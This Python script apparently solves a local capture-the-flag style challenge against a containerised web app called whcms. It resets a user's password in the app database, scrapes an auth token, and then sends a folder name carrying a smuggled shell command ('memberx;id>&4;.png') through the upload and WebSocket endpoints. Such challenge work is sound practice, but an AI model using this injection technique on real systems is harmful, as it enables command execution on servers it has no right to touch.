#!/usr/bin/env python3
import base64
import hashlib
import json
import os
import re
import shutil
import socket
import sqlite3
import struct
import subprocess
import time
import urllib.request
from http.cookiejar import CookieJar
from pathlib import Path


ROOT = Path(__file__).resolve().parents[2]
ATTEMPT = ROOT / "solve" / "attempt-codex-02"
WORK = ATTEMPT / "work" / "member-process-containerfs"
IMAGE = "whcms-codex02-init:latest"
NAME = "whcms-codex02-containerfs"
PORT = 18083


def run(cmd, check=False, **kwargs):
    p = subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, **kwargs)
    if check and p.returncode != 0:
        raise RuntimeError(f"cmd failed {cmd}: rc={p.returncode}\nstdout={p.stdout[-2000:]}\nstderr={p.stderr[-4000:]}")
    return p


def wait_http():
    for _ in range(360):
        st = run(["docker", "inspect", "-f", "{{.State.Running}} {{.State.ExitCode}}", NAME])
        if "false" in st.stdout:
            logs = run(["docker", "logs", NAME])
            raise RuntimeError(f"container exited while waiting: {st.stdout.strip()}\n{logs.stdout[-4000:]}\n{logs.stderr[-4000:]}")
        try:
            urllib.request.urlopen(f"http://127.0.0.1:{PORT}/", timeout=0.25).read()
            return
        except Exception:
            time.sleep(0.25)
    logs = run(["docker", "logs", NAME])
    raise RuntimeError(f"container not ready\n{logs.stdout[-4000:]}\n{logs.stderr[-4000:]}")


def create_and_init():
    if WORK.exists():
        shutil.rmtree(WORK)
    WORK.mkdir(parents=True)
    run(["docker", "rm", "-f", NAME])
    run(["docker", "create", "--name", NAME, "--platform", "linux/amd64", "-p", f"127.0.0.1:{PORT}:3000", IMAGE], check=True)
    run(["docker", "start", NAME], check=True)
    wait_http()
    # Copy initialized DB out, patch reader password, and copy it back into the stopped container.
    run(["docker", "cp", f"{NAME}:/app/data/whcms.sqlite", str(WORK / "whcms.sqlite")], check=True)
    run(["docker", "stop", NAME], check=True)
    con = sqlite3.connect(WORK / "whcms.sqlite")
    con.execute("update users set password_hash=? where username='reader'", (hashlib.sha256(b"readerpw").hexdigest(),))
    con.commit()
    con.close()
    os.chmod(WORK / "whcms.sqlite", 0o666)
    run(["docker", "cp", str(WORK / "whcms.sqlite"), f"{NAME}:/app/data/whcms.sqlite"], check=True)
    run(["docker", "start", NAME], check=True)
    wait_http()


def http_get(opener, path):
    with opener.open(f"http://127.0.0.1:{PORT}{path}", timeout=8) as r:
        raw = r.read()
        return r.status, r.geturl(), dict(r.headers.items()), raw.decode("utf-8", "replace")


def multipart(fields, files):
    boundary = "----codex" + os.urandom(8).hex()
    out = []
    for name, value in fields.items():
        out.append(f"--{boundary}\r\nContent-Disposition: form-data; name=\"{name}\"\r\n\r\n{value}\r\n".encode())
    for name, (filename, content, ctype) in files.items():
        out.append(f"--{boundary}\r\nContent-Disposition: form-data; name=\"{name}\"; filename=\"{filename}\"\r\nContent-Type: {ctype}\r\n\r\n".encode() + content + b"\r\n")
    out.append(f"--{boundary}--\r\n".encode())
    return boundary, b"".join(out)


def upload(opener, folder):
    boundary, body = multipart({"folder": folder}, {"file": ("tiny.png", b"\x89PNG\r\n\x1a\nprobe", "image/png")})
    req = urllib.request.Request(
        f"http://127.0.0.1:{PORT}/upload",
        data=body,
        method="POST",
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
    )
    with opener.open(req, timeout=10) as r:
        raw = r.read()
        return r.status, r.geturl(), dict(r.headers.items()), raw.decode("utf-8", "replace")


def ws_frame(payload):
    data = payload.encode()
    key = os.urandom(4)
    if len(data) < 126:
        hdr = b"\x81" + bytes([0x80 | len(data)])
    else:
        hdr = b"\x81" + bytes([0x80 | 126]) + struct.pack("!H", len(data))
    return hdr + key + bytes(b ^ key[i % 4] for i, b in enumerate(data))


def recv_frame(sock):
    sock.settimeout(4)
    try:
        h = sock.recv(2)
        if len(h) < 2:
            return None
        b1, b2 = h
        length = b2 & 0x7F
        if length == 126:
            length = struct.unpack("!H", sock.recv(2))[0]
        elif length == 127:
            length = struct.unpack("!Q", sock.recv(8))[0]
        mask = sock.recv(4) if b2 & 0x80 else b""
        data = b""
        while len(data) < length:
            data += sock.recv(length - len(data))
        if mask:
            data = bytes(b ^ mask[i % 4] for i, b in enumerate(data))
        return {"opcode": b1, "payload": data.decode("utf-8", "replace")}
    except Exception as e:
        return {"error": type(e).__name__, "message": str(e)}


def ws_exchange(token, process_name):
    sock = socket.create_connection(("127.0.0.1", PORT), timeout=5)
    key = base64.b64encode(os.urandom(16)).decode()
    req = (
        "GET /ws HTTP/1.1\r\n"
        f"Host: 127.0.0.1:{PORT}\r\n"
        "Upgrade: websocket\r\n"
        "Connection: Upgrade\r\n"
        f"Sec-WebSocket-Key: {key}\r\n"
        "Sec-WebSocket-Version: 13\r\n\r\n"
    )
    sock.sendall(req.encode())
    hs = b""
    while b"\r\n\r\n" not in hs:
        hs += sock.recv(1024)
    frames = [{"handshake": hs.decode("iso-8859-1", "replace")}]
    for msg in [{"type": "auth", "token": token}, {"type": "process", "name": process_name}]:
        wire = json.dumps(msg, separators=(",", ":"))
        sock.sendall(ws_frame(wire))
        frames.append({"send": wire, "recv": recv_frame(sock)})
    sock.close()
    return frames


def main():
    result = {}
    try:
        create_and_init()
        cj = CookieJar()
        opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), urllib.request.HTTPRedirectHandler())
        status, final_url, headers, body = http_get(opener, "/login?username=reader&password=readerpw")
        result["login"] = {"status": status, "final_url": final_url, "cookies": [c.name + "=" + c.value for c in cj], "body_preview": body[:500]}
        status, final_url, headers, dashboard = http_get(opener, "/dashboard")
        token_match = re.search(r"[A-Za-z0-9_-]{20,}\.[0-9a-f]{80}", dashboard)
        token = token_match.group(0) if token_match else ""
        result["dashboard"] = {"status": status, "final_url": final_url, "token_found": bool(token), "token": token, "body_preview": dashboard[:1200]}
        folder = "memberx;id>&4;.png"
        try:
            up = upload(opener, folder)
            result["upload"] = {"status": up[0], "final_url": up[1], "headers": up[2], "body_preview": up[3][:800]}
        except Exception as e:
            result["upload_error"] = repr(e)
        result["ws"] = ws_exchange(token, folder) if token else "no token"
        result["logs"] = run(["docker", "logs", NAME]).stdout[-3000:]
    finally:
        run(["docker", "rm", "-f", NAME])
    out = ATTEMPT / "local_member_process_containerfs.json"
    out.write_text(json.dumps(result, indent=2, sort_keys=True))
    print(json.dumps(result, indent=2, sort_keys=True)[:6000])


if __name__ == "__main__":
    main()
